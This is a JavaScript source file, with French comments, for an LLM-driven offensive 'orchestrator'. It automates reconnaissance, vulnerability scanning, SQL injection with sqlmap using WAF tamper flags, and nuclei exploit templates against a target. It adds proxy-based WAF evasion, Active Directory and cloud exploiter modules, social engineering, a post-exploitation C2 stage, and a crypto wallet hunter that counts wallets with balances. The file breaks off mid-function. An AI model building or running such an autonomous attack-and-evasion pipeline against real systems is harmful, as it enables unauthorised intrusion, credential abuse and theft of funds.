#!/usr/bin/env node
/**
 * Multi-Vector Orchestrator v6.1 — Production Grade
 *
 * Intégration réelle Brain v6 + Stealth Pro + Intel Amp + Chain Builder:
 * - Le Stealth Engine profile le WAF et les headers
 * - L'Intel Amplifier analyse la surface d'attaque
 * - Le Brain décide les actions prioritaires
 * - L'Orchestrator exécute les tâches avec les params WAF-aware
 * - Le Chain Builder propose des chaînes exploit
 */

const path = require('path');
const fs = require('fs');
const { spawn, execSync } = require('child_process');

class OrchestratorV6 {
  constructor(config = {}) {
    this.config = {
      maxConcurrentTasks: config.maxConcurrentTasks || 8,
      taskTimeout: config.taskTimeout || 600000,
      iterationDelay: config.iterationDelay || 2000,
      stealthMode: config.stealthMode !== false,
      autoChain: config.autoChain !== false,
      outputDir: config.outputDir || './output',
      ...config
    };

    this.BrainV6 = null;
    this.Stealth = null;
    this.Intel = null;
    this.ChainBuilder = null;

    this.state = {
      status: 'idle',
      target: null,
      domain: null,
      startTime: null,
      currentPhase: 'init',
      activeTasks: new Map(),
      completedTasks: [],
      taskHistory: [],
      errors: [],
      wafDetected: false,
      wafType: null,
      wafBypasses: [],
      toolFailures: new Map(),
      circuitBreakers: new Map(),
    };

    this.metrics = {
      totalTasks: 0,
      successfulTasks: 0,
      failedTasks: 0,
      skippedTasks: 0,
      phaseTiming: {},
    };

    this.onLog = config.onLog || console.log;
    this.onFinding = config.onFinding || (() => {});
    this.onProgress = config.onProgress || (() => {});

    this.ensureDirectories();
  }

  ensureDirectories() {
    for (const d of [this.config.outputDir, path.join(this.config.outputDir, 'tasks'), path.join(this.config.outputDir, 'reports'), './intel/profiles']) {
      if (!fs.existsSync(d)) fs.mkdirSync(d, { recursive: true });
    }
  }

  async loadOmniPlus() {
    try {
      const OmniPlus = require('./omni-plus');
      // Fusionner la config existante avec les sections v7/v8/modules
      const omniCfg = {
        ...this.config,
        v7: this.config.v7 || {},
        v8: this.config.v8 || {},
        modules: this.config.modules || {}
      };
      this.OmniPlus = new OmniPlus(omniCfg);
      const stats = await this.OmniPlus.init();
      this.log(`[OMNI+] Loaded ${stats.loaded}/${stats.loaded + stats.failed} modules`, 'info');
      if (stats.failed > 0) this.log(`[OMNI+] ${stats.failed} module(s) failed to load`, 'warn');
    } catch (e) {
      this.log(`[OMNI+] Integration not available: ${e.message}`, 'warn');
      this.OmniPlus = null;
    }
  }

  /**
   * Initialisation et vérification des outils disponibles
   */
  async initialize(target) {
    const PhantomBrainV6 = require('./phantom-brain-v6');
    const StealthEnginePro = require('./stealth-engine-pro');
    const IntelAmplifier = require('./intel-amplifier');
    const ChainBuilder = require('./chain-builder');

    this.BrainV6 = new PhantomBrainV6({
      apiKey: process.env.OPENROUTER_API_KEY,
      model: process.env.OPENROUTER_MODEL,
      maxIterations: 50,
      logger: { log: (msg, lvl) => this.log(msg, lvl === 'brain' ? 'info' : lvl) }
    });

    this.Stealth = new StealthEnginePro({
      proxyFile: '/home/mass/pentest/proxies.txt',
      torEnabled: false,
      requestDelay: { min: 300, max: 2000 },
      payloadEncoding: true,
      rateLimit: { maxRPS: 8 },
      logger: { info: (m) => this.log(m, 'info'), warn: (m) => this.log(m, 'warn'), error: (m) => this.log(m, 'error') }
    });

    this.Intel = new IntelAmplifier({ profileDir: './intel/profiles', learningRate: 0.3 });
    this.ChainBuilder = new ChainBuilder({ maxChainLength: 5, minProbability: 0.2 });

    this.state.target = target;
    this.state.domain = this.extractDomain(target);
    this.state.startTime = Date.now();
    this.state.status = 'running';

    // Vérifier les outils disponibles
    const availableTools = this.checkAvailableTools();
    this.log(`[ORCH] Tools available: ${availableTools.filter(t => t.available).length}/${availableTools.length}`);
    for (const t of availableTools.filter(t => !t.available)) {
      this.log(`[ORCH]   ❌ ${t.name} missing`, 'warn');
    }

    this.log(`[ORCH] Initialized | Brain v6 | OMNI+ | v7 Senior Agent`);
    this.log(`[ORCH] Concurrency: ${this.config.maxConcurrentTasks} | Target: ${target}`);
  }

  checkAvailableTools() {
    const tools = [
      'nmap', 'nuclei', 'httpx', 'whatweb', 'sqlmap', 'ffuf',
      'subfinder', 'gau', 'katana', 'gobuster', 'amass'
    ];
    return tools.map(name => ({
      name,
      available: this.resolveToolPath(name) !== null
    }));
  }

  /**
   * Point d'entrée principal
   */
  async execute(target) {
    try {
      await this.initialize(target);
      await this.loadOmniPlus();

      // Phase 0: Profilage HTTP + WAF + Intel + Brain stratégie
      await this.runPhase('profile', () => this.phaseProfiling(target));

      // Phase 1: Reconnaissance multi-tool
      await this.runPhase('recon', () => this.phaseRecon(target));

      // Phase 2: Scanning approfondi
      await this.runPhase('scan', () => this.phaseScan(target));

      // Phase 3: Exploitation brain-driven
      await this.runPhase('exploit', () => this.phaseExploit(target));

      // Phase 4: Chain building
      await this.runPhase('chain', () => this.phaseChaining(target));

      // Phase 5: Rapport
      await this.runPhase('report', () => this.phaseReport(target));

      // Phase 5b: Wallet hunting (post-scan)
      try {
        const { CryptoWalletHunter } = require('./crypto-wallet-hunter');
        const walletDir = path.join(this.config.outputDir || './output', 'wallets');
        const walletHunter = new CryptoWalletHunter(walletDir, { rateLimitRpm: 30 });
        const walletResults = await walletHunter.runScan(this.config.outputDir || './output', { deepScan: false, chains: ['btc', 'eth', 'sol'] });
        if (walletResults.summary.totalWallets > 0) {
          this.log(`[WALLET] ${walletResults.summary.totalWallets} wallets found, ${walletResults.summary.hotWallets} with balance (~$${walletResults.summary.totalValueUsd.toFixed(2)})`, 'info');
          if (this.BrainV6) this.BrainV6.state.findings.push({ type: 'wallet_hunt', ...walletResults.summary });
        }
      } catch (e) { this.log(`[WALLET] Scan skipped: ${e.message}`, 'debug'); }

      // OMNI+ pipeline: validation → exploitation → rapport HTML → RAG
      if (this.OmniPlus && this.OmniPlus.initialized) {
        try {
          const pipelineResult = await this.OmniPlus.pipeline(
            target,
            this.BrainV6?.state?.findings || [],
            [],
            { wafDetected: this.state.wafDetected, meta: {} }
          );
          this.log(`[OMNI+] Pipeline: ${pipelineResult.validated.length} validés, ${pipelineResult.exploited.length} exploités`, 'info');
          if (this.BrainV6) this.BrainV6.state.findings = pipelineResult.validated;

          await this.OmniPlus.learnFromSession(pipelineResult.validated, `session_${Date.now()}`).catch(() => {});

          if (pipelineResult.report) {
            this.log(`[OMNI+] Rapport HTML: ${pipelineResult.report.path}`, 'info');
          }
        } catch (e) {
          this.log(`[OMNI+] Pipeline error: ${e.message}`, 'warn');
        }
      }

      // V7 — Senior Agent: browser + think + exploit + CISO report
      const v7enabled = this.config.v7?.enabled !== false;
      if (v7enabled && this.OmniPlus && this.OmniPlus.initialized) {
        await this.runPhase('v7_senior', () => this.phaseV7(target));
      }

      // V8 — Enterprise: AD + Cloud + Mobile + Social + Fuzz + C2
      const v8enabled = this.config.v8?.enabled !== false;
      if (v8enabled && this.OmniPlus && this.OmniPlus.initialized) {
        await this.runPhase('v8_enterprise', () => this.phaseV8(target));
      }

      // V8.5 — Exploitation: bypass → exploit → extract → post-exploit
      if (v8enabled && this.OmniPlus && this.OmniPlus.initialized) {
        await this.runPhase('v8_5_exploitation', () => this.phaseV8_5(target));
      }

      return {
        success: true,
        findings: this.BrainV6?.state?.findings || [],
        chains: this.ChainBuilder?.generatedChains || [],
        metrics: this.getMetrics(),
        phaseTiming: this.metrics.phaseTiming,
        outputDir: this.config.outputDir
      };
    } catch (err) {
      this.log(`[ORCH] Fatal: ${err.message}`, 'error');
      this.state.status = 'error';
      return {
        success: false,
        error: err.message,
        partialFindings: this.BrainV6?.state?.findings || [],
        metrics: this.getMetrics()
      };
    }
  }

  async runPhase(phaseName, phaseFn) {
    const t0 = Date.now();
    this.state.currentPhase = phaseName;
    this.log(`\n[ORCH] ═══ Phase: ${phaseName.toUpperCase()} ═══`);
    try { await phaseFn(); } catch (e) { this.log(`[ORCH] ${phaseName} error: ${e.message}`, 'warn'); }
    const dur = Date.now() - t0;
    this.metrics.phaseTiming[phaseName] = dur;
    this.log(`[ORCH] ${phaseName}: ${(dur / 1000).toFixed(1)}s`);
  }

  /**
   * Phase 0: Profilage complet
   * 1. Requête HTTP via Stealth Engine (WAF detection + headers)
   * 2. Analyse Intel Amplifier (tech stack + attack surface)
   * 3. Brain: analyse stratégique et prédictions
   */
  async phaseProfiling(target) {
    this.log('[ORCH] Probing target via Stealth Engine...');

    let probeResult = null;
    try {
      probeResult = await this.Stealth.executeRequest(target);
      this.log(`[ORCH] HTTP ${probeResult.statusCode} | Latency: ${probeResult.latency}ms | Proxy: ${probeResult.proxy || 'direct'}`);
    } catch (e) {
      this.log(`[ORCH] Probe failed: ${e.message}`, 'warn');
    }

    if (probeResult) {
      // WAF détection
      if (probeResult.wafDetected) {
        this.state.wafDetected = true;
        this.state.wafType = probeResult.wafProfile?.waf || 'generic';
        this.state.wafBypasses = probeResult.wafProfile?.bypassTechniques || [];
        this.log(`[ORCH] ⚠ WAF: ${this.state.wafType} | Bypasses: ${this.state.wafBypasses.join(', ')}`, 'warn');
        // Informer le Brain du WAF
        this.BrainV6.state.wafType = this.state.wafType;
        this.BrainV6.state.wafBypasses = this.state.wafBypasses;
      }

      // Intel: analyse des headers + body
      const domain = this.state.domain;
      await this.Intel.analyze(domain, {
        headers: probeResult.headers,
        body: probeResult.body?.slice(0, 50000),
        cookies: probeResult.headers?.['set-cookie'] ? [probeResult.headers['set-cookie']] : [],
      });

      const intelProfile = this.Intel.getProfile(domain);
      if (intelProfile) {
        this.log(`[ORCH] Attack score: ${intelProfile.attackScore}/100`);
        const allTechs = Object.entries(intelProfile.technologies)
          .flatMap(([cat, techs]) => techs.map(t => `${cat}:${t.name}`));
        if (allTechs.length > 0) {
          this.log(`[ORCH] Tech: ${allTechs.slice(0, 8).join(', ')}`);
        }
      }
    }

    // Brain: profilage + stratégie
    await this.BrainV6.profileTarget(target);
    await this.BrainV6.formulateStrategy();

    // Plan d'évasion stealth si WAF
    if (this.state.wafDetected && this.config.stealthMode) {
      const evasionPlan = this.Stealth.getEvasionPlan(probeResult?.wafProfile);
      this.log(`[ORCH] Evasion plan: ${evasionPlan.layers?.join(' → ')} | Timing: ${evasionPlan.timingProfile}`);
    }
  }

  /**
   * Phase 1: Reconnaissance multi-source
   */
  async phaseRecon(target) {
    this.log('[ORCH] Multi-vector recon...');

    const reconTasks = [
      {
        tool: 'httpx',
        args: ['-u', target, '-sc', '-title', '-tech-detect', '-cdn', '-json', '-silent', '-o', this.taskOutputFile('recon_httpx')],
        priority: 'critical',
        stealth: false,
        reason: 'HTTP probing with tech detection'
      },
      {
        tool: 'whatweb',
        args: ['-q', target, '--log-verbose', this.taskOutputFile('recon_whatweb')],
        priority: 'critical',
        stealth: false,
        reason: 'Deep tech fingerprinting'
      },
      {
        tool: 'subfinder',
        args: ['-d', this.state.domain, '-silent', '-o', this.taskOutputFile('recon_subfinder')],
        priority: 'high',
        stealth: false,
        reason: 'Passive subdomain enumeration'
      },
      {
        tool: 'gau',
        args: ['--subs', target, '-o', this.taskOutputFile('recon_gau_urls')],
        priority: 'high',
        stealth: false,
        reason: 'Historical URL collection'
      },
    ];

    const results = await this.executeConcurrent(reconTasks);
    this.log(`[ORCH] Recon: ${results.filter(r => r.success).length}/${results.length}`);

    // Enrichir le profil Intel avec les résultats
    for (const r of results) {
      if (r.success && r.stdout?.length > 50) {
        await this.BrainV6.reflect({
          action: { tool: r.tool, type: 'recon' },
          result: { success: true, stdout: r.stdout.substring(0, 50000), exitCode: r.exitCode }
        });
        // Extraire des URLs pour le profil Intel
        if (r.tool === 'gau' || r.stdout.includes('http')) {
          const urls = r.stdout.split('\n').filter(l => l.startsWith('http')).slice(0, 200);
          if (urls.length > 0) {
            await this.Intel.analyze(this.state.domain, { endpoints: urls });
          }
        }
      }
    }
  }

  /**
   * Phase 2: Scanning approfondi avec paramètres WAF-aware
   */
  async phaseScan(target) {
    this.log('[ORCH] Deep enumeration...');

    const domain = this.state.domain;
    const profile = this.Intel.getProfile(domain);

    // Ajuster le rate limiting si WAF détecté
    const rlFlag = this.state.wafDetected ? ['-rl', '5'] : ['-rl', '30'];
    const delayFlag = this.state.wafDetected ? ['-delay', '500'] : [];

    const scanTasks = [
      {
        tool: 'nuclei',
        args: ['-u', target, '-severity', 'critical,high,medium', '-json', '-o', this.taskOutputFile('scan_nuclei'), '-nc', '-silent', ...rlFlag],
        priority: 'critical',
        reason: 'Vulnerability template scan'
      },
      {
        tool: 'ffuf',
        args: ['-u', `${target}/FUZZ`, '-w', this.resolveWordlist('dirb-common.txt'), '-t', this.state.wafDetected ? '20' : '50', '-ac', ...delayFlag, '-o', this.taskOutputFile('scan_ffuf')],
        priority: 'high',
        reason: 'Directory bruteforce'
      },
    ];

    // Fuzzing des endpoints connus
    const endpoints = profile?.attackSurface?.endpoints || [];
    const apiEndpoints = profile?.attackSurface?.apiEndpoints || [];

    for (const ep of [...endpoints, ...apiEndpoints].slice(0, 5)) {
      const epPath = ep.startsWith('/') ? ep : '/' + ep;
      scanTasks.push({
        tool: 'ffuf',
        args: ['-u', `${target}${epPath}?FUZZ=test`, '-w', this.resolveWordlist('params.txt'), '-t', '20', '-ac'],
        priority: 'medium',
        reason: `Param fuzzing: ${epPath}`
      });
    }

    // Si le profil recommande des scans spécifiques
    const vectors = profile?.recommendations?.attackVectors || [];
    if (vectors.some(v => v.vector.includes('GraphQL'))) {
      scanTasks.push({
        tool: 'ffuf',
        args: ['-u', `${target}/FUZZ`, '-w', this.resolveWordlist('graphql.txt'), '-t', '20', '-ac'],
        priority: 'high',
        reason: 'GraphQL endpoint discovery'
      });
    }

    const results = await this.executeConcurrent(scanTasks);
    this.log(`[ORCH] Scan: ${results.filter(r => r.success).length}/${results.length}`);

    for (const r of results) {
      if (r.success && r.stdout?.length > 50) {
        await this.BrainV6.reflect({
          action: { tool: r.tool, type: 'scan' },
          result: { success: true, stdout: r.stdout.substring(0, 50000), exitCode: r.exitCode }
        });
        // Extraire les trouvailles
        const findings = this.BrainV6.extractFindings(r.stdout, { tool: r.tool, type: 'scan' });
        for (const f of findings) {
          this.BrainV6.state.findings.push(f);
          this.onFinding(f);
        }
      }
    }
  }

  /**
   * Phase 3: Exploitation brain-driven
   * Les décisions viennent du Brain, les paramètres du Stealth
   */
  async phaseExploit(target) {
    this.log('[ORCH] Targeted exploitation...');

    const domain = this.state.domain;
    const profile = this.Intel.getProfile(domain);
    const vectors = profile?.recommendations?.attackVectors || [];

    // Brain décide la prochaine action
    let brainAction;
    try {
      brainAction = await this.BrainV6.reasonNextAction();
      this.log(`[ORCH] Brain action: ${brainAction.tool || 'scan'} — ${brainAction.reason || 'auto'}`);
    } catch (e) {
      brainAction = this.BrainV6.getDefaultAction();
    }

    const exploitTasks = [];
    const wafTamperFlags = this.buildWAFTamperFlags();

    // SQLi si recommandé par le Brain ou l'Intel
    const shouldSQLi = vectors.some(v => v.vector.toLowerCase().includes('sql')) ||
                       brainAction.tool === 'sqlmap' ||
                       brainAction.type === 'exploit';

    if (shouldSQLi) {
      const sqlmapArgs = ['-u', target, '--batch', '--random-agent', '--level', '2', '--risk', '1', '--time-sec', '5', '--delay', this.state.wafDetected ? '3' : '1'];
      if (wafTamperFlags.length > 0) {
        sqlmapArgs.push('--tamper=' + wafTamperFlags.join(','));
      }
      exploitTasks.push({
        tool: 'sqlmap',
        args: sqlmapArgs,
        priority: 'critical',
        reason: 'Automated SQL injection exploitation',
        timeout: this.config.taskTimeout * 2
      });
    }

    // Nuclei exploit templates (toujours utile)
    const nucleiTags = ['exploit', 'rce', 'sqli', 'lfi', 'ssrf', 'ssti', 'xss', 'idor'].join(',');
    exploitTasks.push({
      tool: 'nuclei',
      args: ['-u', target, '-tags', nucleiTags, '-json', '-o', this.taskOutputFile('exploit_nuclei'), '-nc', '-silent', '-rl', this.state.wafDetected ? '3' : '15'],
      priority: 'critical',
      reason: 'Exploit template scanning'
    });

    // Default creds
    exploitTasks.push({
      tool: 'nuclei',
      args: ['-u', target, '-tags', 'default-login,panel,exposed-panel', '-json', '-o', this.taskOutputFile('exploit_defaults'), '-nc', '-silent'],
      priority: 'high',
      reason: 'Default credentials detection'
    });

    // Katana crawl pour découverte d'endpoints additionnels
    exploitTasks.push({
      tool: 'katana',
      args: ['-u', target, '-silent', '-jc', '-kf', 'all', '-d', '3', '-o', this.taskOutputFile('exploit_katana')],
      priority: 'medium',
      reason: 'Endpoint crawling for attack surface expansion'
    });

    this.log(`[ORCH] ${exploitTasks.length} exploit tasks prepared`);
    const results = await this.executeConcurrent(exploitTasks);

    // Analyser chaque résultat
    for (const r of results) {
      if (!r.success) {
        this.recordToolFailure(r.tool);
        continue;
      }

      if (r.stdout?.length > 30) {
        // Extraction de trouvailles via Brain
        const findings = this.BrainV6.extractFindings(r.stdout, { tool: r.tool, type: 'exploit' });
        for (const f of findings) {
          this.BrainV6.state.findings.push(f);
          this.onFinding(f);
          this.log(`[ORCH] Finding: [${f.severity.toUpperCase()}] ${f.evidence?.slice(0, 80)}`);
        }

        // Brain: réfléchir sur le résultat
        await this.BrainV6.reflect({
          action: { tool: r.tool, type: 'exploit' },
          result: { success: true, stdout: r.stdout.substring(0, 100000), exitCode: r.exitCode }
        });

        // Intel: enregistrer le résultat pour apprentissage
        this.Intel.recordAttackResult(this.state.domain, 'exploit', r.tool, findings.length > 0, {
          findingsCount: findings.length,
          duration: r.duration
        });
      }
    }

    this.log(`[ORCH] Exploit done: ${this.BrainV6.state.findings.length} total findings`);
  }

  /**
   * Phase 4: Construction de chaînes d'exploit
   */
  async phaseChaining(target) {
    if (!this.config.autoChain) {
      this.log('[ORCH] Auto-chaining disabled');
      return;
    }

    const findings = this.BrainV6?.state?.findings || [];
    if (findings.length === 0) {
      this.log('[ORCH] No findings to chain');
      return;
    }

    this.log(`[ORCH] Building chains from ${findings.length} findings...`);

    const targetProfile = {
      technologies: this.Intel.getProfile(this.state.domain)?.technologies || {}
    };

    const analysis = this.ChainBuilder.analyze(findings, targetProfile);
    this.log(`[ORCH] ${analysis.totalChains} chains | Best: ${analysis.recommendedChain?.name || 'none'} (P=${(analysis.recommendedChain?.probability * 100 || 0).toFixed(0)}%)`);

    const topChains = this.ChainBuilder.getRecommendedChains(3);
    for (const c of topChains) {
      const sim = await this.ChainBuilder.simulateChain(c);
      this.log(`[ORCH]   ${c.name} | P=${(c.probability * 100).toFixed(0)}% | ${c.difficulty} | ${sim.simulatedSuccess ? 'SIM:OK' : 'SIM:FAIL'}`);
    }

    if (topChains.length > 0) {
      await this.BrainV6.think({
        type: 'chain_building',
        findings,
        chains: topChains.map(c => ({ name: c.name, probability: c.probability, steps: c.steps.length, impact: c.impact })),
        mission: 'Analyze exploit chains and recommend execution priority'
      });
    }
  }

  /**
   * Phase 5: Rapport consolidé
   */
  async phaseReport(target) {
    this.log('[ORCH] Generating report...');

    const report = await this.BrainV6.generateFinalReport([]);

    const outputPath = path.join(this.config.outputDir, `orchestrator_report_${Date.now()}.json`);
    const reportData = {
      target,
      timestamp: new Date().toISOString(),
      duration: Date.now() - this.state.startTime,
      phases: this.metrics.phaseTiming,
      findings: this.BrainV6?.state?.findings || [],
      strategies: this.BrainV6?.state?.strategiesHistory || [],
      chains: this.ChainBuilder?.getChainsSummary() || {},
      intel: this.Intel?.getProfilesSummary() || [],
      stealth: this.Stealth?.getStatus() || {},
      aiReport: report,
      metrics: this.getMetrics(),
      waf: { detected: this.state.wafDetected, type: this.state.wafType }
    };

    fs.writeFileSync(outputPath, JSON.stringify(reportData, null, 2));

    // Markdown
    const mdPath = outputPath.replace('.json', '.md');
    let md = `# OMNI v6 Orchestrator Report\n\n`;
    md += `**Target:** ${target}\n**Duration:** ${(reportData.duration / 1000).toFixed(1)}s\n`;
    md += `**Date:** ${reportData.timestamp}\n**WAF:** ${this.state.wafDetected ? this.state.wafType : 'none'}\n\n`;
    md += `## Findings (${reportData.findings.length})\n\n`;
    for (const f of reportData.findings.slice(0, 100)) {
      md += `- **[${(f.severity || 'info').toUpperCase()}]** ${f.tool || '?'}: ${(f.evidence || f.title || f.source || '').slice(0, 200)}\n`;
    }
    md += `\n## Chains\n\n`;
    const topChains = reportData.chains?.topChains || [];
    for (const c of topChains) {
      md += `- **${c.name}** (P: ${(c.probability * 100).toFixed(0)}%, Impact: ${c.impact}, Difficulty: ${c.difficulty})\n`;
    }
    md += `\n## Intel Profile\n\n`;
    const intelProfile = this.Intel.getProfile(this.state.domain);
    if (intelProfile) {
      md += `- **Attack Score:** ${intelProfile.attackScore}/100\n`;
      const allTechs = Object.entries(intelProfile.technologies)
        .filter(([, t]) => t.length > 0)
        .map(([cat, techs]) => `- ${cat}: ${techs.map(t => t.name).join(', ')}`).join('\n');
      md += allTechs + '\n';
    }
    fs.writeFileSync(mdPath, md);

    this.log(`[ORCH] Report: ${outputPath}`);
    this.log(`[ORCH] Report (MD): ${mdPath}`);
  }

  /**
   * Phase V7 — Senior Agent : raisonnement profond + browser + CISO
   */
  async phaseV7(target) {
    this.log('[ORCH] V7 Senior Agent — Browser + Reasoning + CISO Report');

    const v7 = this.config.v7 || {};
    const findings = this.BrainV6?.state?.findings || [];
    const intelProfile = this.Intel?.getProfile(this.state.domain);

    // 1. Browser Agent (LLM + Playwright)
    if (v7.browser_agent?.enabled !== false && this.OmniPlus?.get('browserAgent')) {
      try {
        this.log('[V7] Starting Browser Agent (LLM + Playwright)...');
        const browserResult = await this.OmniPlus.runBrowserAgent(target, 'Analyze the application for business logic flaws, auth bypass, and complex vulnerabilities');
        this.log(`[V7] Browser: ${browserResult.findings?.length || 0} findings in ${browserResult.iterations || 0} iterations`);

        if (browserResult.findings?.length > 0) {
          for (const f of browserResult.findings) {
            if (this.BrainV6) this.BrainV6.state.findings.push(f);
            this.onFinding(f);
          }
        }
        this._v7BrowserCtx = browserResult;
      } catch (e) {
        this.log(`[V7] Browser Agent error: ${e.message}`, 'warn');
      }
    }

    // 2. LLM Thinker (deep reasoning + chains)
    if (v7.llm_thinker?.enabled !== false && this.OmniPlus?.get('thinker')) {
      try {
        this.log('[V7] Running LLM Thinker (deep reasoning)...');
        const techStack = intelProfile ? Object.values(intelProfile.technologies || {}).flat().map(t => t.name) : [];
        const thinkerResult = await this.OmniPlus.thinkDeep({
          target, scanResults: findings,
          browserFindings: this._v7BrowserCtx?.findings || [],
          techStack, endpoints: intelProfile?.attackSurface?.endpoints || [],
          xhrLog: this._v7BrowserCtx?.xhrLog || [],
        });
        this.log(`[V7] Thinker: ${thinkerResult.totalChains || 0} chains proposed`);

        if (thinkerResult.chains?.length > 0 && this.ChainBuilder) {
          this.ChainBuilder.generatedChains = [
            ...(this.ChainBuilder.generatedChains || []),
            ...thinkerResult.chains.map(c => ({
              name: c.name, probability: c.probability, impact: c.impact,
              difficulty: c.difficulty, steps: c.steps || [],
              description: c.description, source: 'v7_thinker'
            }))
          ];
        }
        this._v7ThinkerCtx = thinkerResult;
      } catch (e) {
        this.log(`[V7] Thinker error: ${e.message}`, 'warn');
      }
    }

    // 3. ExploitDB recommendations
    if (v7.exploitdb?.enabled !== false && this.OmniPlus?.get('exploitdb')) {
      try {
        const techStack = intelProfile ? Object.values(intelProfile.technologies || {}).flat().map(t => t.name) : [];
        const recs = await this.OmniPlus.recommendExploits(techStack, findings);
        if (recs.length > 0) this.log(`[V7] ExploitDB: ${recs.length} exploit recommendations`);
      } catch (e) {
        this.log(`[V7] ExploitDB error: ${e.message}`, 'warn');
      }
    }

    // 4. CISO Report
    if (v7.report_writer?.enabled !== false && this.OmniPlus?.get('reportWriter')) {
      try {
        this.log('[V7] Generating CISO report...');
        const cisoResult = await this.OmniPlus.generateCISOReport(target, {
          findings, browserFindings: this._v7BrowserCtx?.findings || [],
          chains: this.ChainBuilder?.generatedChains || [],
          scanMeta: {
            duration: Date.now() - this.state.startTime,
            wafDetected: this.state.wafDetected, wafType: this.state.wafType,
            techStack: intelProfile ? Object.values(intelProfile.technologies || {}).flat().map(t => t.name) : [],
            endpoints: intelProfile?.attackSurface?.endpoints || [],
          },
          thinkerResult: this._v7ThinkerCtx || null
        });
        if (cisoResult.path) this.log(`[V7] CISO Report: ${cisoResult.path} (risk: ${cisoResult.riskScore}/100)`);
      } catch (e) {
        this.log(`[V7] CISO Report error: ${e.message}`, 'warn');
      }
    }
  }

  /**
   * Phase V8 -- Enterprise : AD + Cloud + Mobile + Social + Fuzz + C2
   */
  async phaseV8(target) {
    this.log('[ORCH] V8 Enterprise -- AD/Cloud/Mobile/Social/Fuzz/C2');

    const v8 = this.config.v8 || {};
    const findings = this.BrainV6?.state?.findings || [];
    const intelProfile = this.Intel?.getProfile(this.state.domain);
    const domain = this.state.domain || '';
    const ctx = {
      log: (m) => this.log(m, 'info'),
      domain,
      techStack: intelProfile ? Object.values(intelProfile.technologies || {}).flat().map(t => t.name) : [],
      endpoints: intelProfile?.attackSurface?.endpoints || [],
      credentials: {
        domain: v8.ad_exploiter?.domain || process.env.AD_DOMAIN || '',
        username: process.env.AD_USERNAME || '',
        password: process.env.AD_PASSWORD || '',
        hash: process.env.AD_HASH || '',
        isDomainAdmin: process.env.AD_IS_DOMAIN_ADMIN === 'true'
      }
    };

    // 1. AD Exploiter
    if (v8.ad_exploiter?.enabled !== false && this.OmniPlus?.get('adExploiter')) {
      try {
        this.log('[V8] Running AD Exploiter...');
        const r = await this.OmniPlus.runADExploiter(target, ctx);
        if (r.findings?.length > 0) {
          for (const f of r.findings) {
            if (this.BrainV6) this.BrainV6.state.findings.push(f);
            this.onFinding(f);
            if (f.severity === 'critical') this.log('[V8-AD] CRITICAL: ' + f.detail, 'warn');
          }
          this.log('[V8] AD: ' + r.findings.length + ' findings');
        }
      } catch (e) { this.log('[V8] AD error: ' + e.message, 'warn'); }
    }

    // 2. Cloud Exploiter
    if (v8.cloud_exploiter?.enabled !== false && this.OmniPlus?.get('cloud')) {
      try {
        this.log('[V8] Running Cloud Exploiter...');
        const r = await this.OmniPlus.runCloudExploiter(target, ctx);
        if (r.findings?.length > 0) {
          for (const f of r.findings) { if (this.BrainV6) this.BrainV6.state.findings.push(f); this.onFinding(f); }
          this.log('[V8] Cloud: ' + r.findings.length + ' findings');
        }
      } catch (e) { this.log('[V8] Cloud error: ' + e.message, 'warn'); }
    }

    // 3. Mobile Pentest
    const isMobile = target.match(/.(apk|ipa|aab)$/i);
    if (isMobile && v8.mobile_pentest?.enabled !== false && this.OmniPlus?.get('mobile')) {
      try {
        this.log('[V8] Running Mobile Pentest...');
        const r = await this.OmniPlus.runMobilePentest(target, ctx);
        if (r.findings?.length > 0) {
          for (const f of r.findings) { if (this.BrainV6) this.BrainV6.state.findings.push(f); this.onFinding(f); }
          this.log('[V8] Mobile: ' + r.findings.length + ' findings');
        }
      } catch (e) { this.log('[V8] Mobile error: ' + e.message, 'warn'); }
    }

    // 4. Social Engineer
    if (v8.social_engineer?.enabled !== false && this.OmniPlus?.get('social')) {
      try {
        this.log('[V8] Running Social Engineer...');
        const r = await this.OmniPlus.runSocialEngineer(domain, ctx);
        if (r.findings?.length > 0) {
          for (const f of r.findings) { if (this.BrainV6) this.BrainV6.state.findings.push(f); this.onFinding(f); }
          this.log('[V8] Social: ' + r.findings.length + ' findings');
        }
      } catch (e) { this.log('[V8] Social error: ' + e.message, 'warn'); }
    }

    // 5. Fuzzing Engine
    if (v8.fuzzing_engine?.enabled !== false && this.OmniPlus?.get('fuzzing')) {
      try {
        this.log('[V8] Running Fuzzing Engine...');
        const r = await this.OmniPlus.runFuzzingEngine(target, { ...ctx, techStack: ctx.techStack, endpoints: ctx.endpoints });
        if (r.findings?.length > 0) {
          for (const f of r.findings) { if (this.BrainV6) this.BrainV6.state.findings.push(f); this.onFinding(f); }
          this.log('[V8] Fuzzing: ' + r.findings.length + ' findings, ' + (r.crashes?.length || 0) + ' crashes');
        }
      } catch (e) { this.log('[V8] Fuzzing error: ' + e.message, 'warn'); }
    }

    // 6. Post-Exploitation C2
    if (v8.post_exploitation_c2?.enabled !== false && this.OmniPlus?.get('c2') && ctx.credentials.username) {
      try {
        this.log('[V8] Running C2/Post-Exploitation...');
        const r = await this.OmniPlus.runC2(target, ctx);
        if (r.findings?.length > 0) {
          for (const f of r.findings) { if (this.BrainV6) this.BrainV6.state.findings.push(f); this.onFinding(f); }
          this.log('[V8] C2: ' + r.findings.length + ' findings');
        }
      } catch (e) { this.log('[V8] C2 error: ' + e.message, 'warn'); }
    }

    this.log('[V8] Enterprise modules complete');
  }

  /**
   * Phase V8.5 -- Exploitation: bypass --> exploit --> extract --> post-exploit
   */
  async phaseV8_5(target) {
    this.log('[ORCH] V8.5 Exploitation -- bypass/exploit/extract/post-exploit');

    const v8 = this.config.v8 || {};
    const findings = this.BrainV6?.state?.findings || [];
    const intelProfile = this.Intel?.getProfile(this.state.domain);
    const ctx = {
      log: (m) => this.log(m, 'info'),
      findings,
      domain: this.state.domain || '',
      techStack: intelProfile ? Object.values(intelProfile.technologies || {}).flat().map(t => t.name) : [],
      endpoints: intelProfile?.attackSurface?.endpoints || [],
      wafType: this.state.wafType || '',
      credentials: {
        username: process.env.AD_USERNAME || '',
        password: process.env.AD_PASSWORD || '',
        hash: process.env.AD_HASH || ''
      }
    };

    // 1. Bypass Engine
    if (v8.bypass_engine?.enabled !== false && this.OmniPlus?.get('bypassEngine')) {
      try {
        this.log('[V8.5] Running Bypass Engine...');
        const r = await this.OmniPlus.runBypassEngine(target, ctx);
        if (r.wafProfile?.detected) {
          this.log('[V8.5] WAF detected: ' + r.wafProfile.type);
          ctx.wafBypasses = r.wafBypasses;
        }
      } catch (e) { this.log('[V8.5] Bypass error: ' + e.message, 'warn'); }
    }

    // 2. Exploitation Engine (auto SQLi dump, RCE, LFI, etc.)
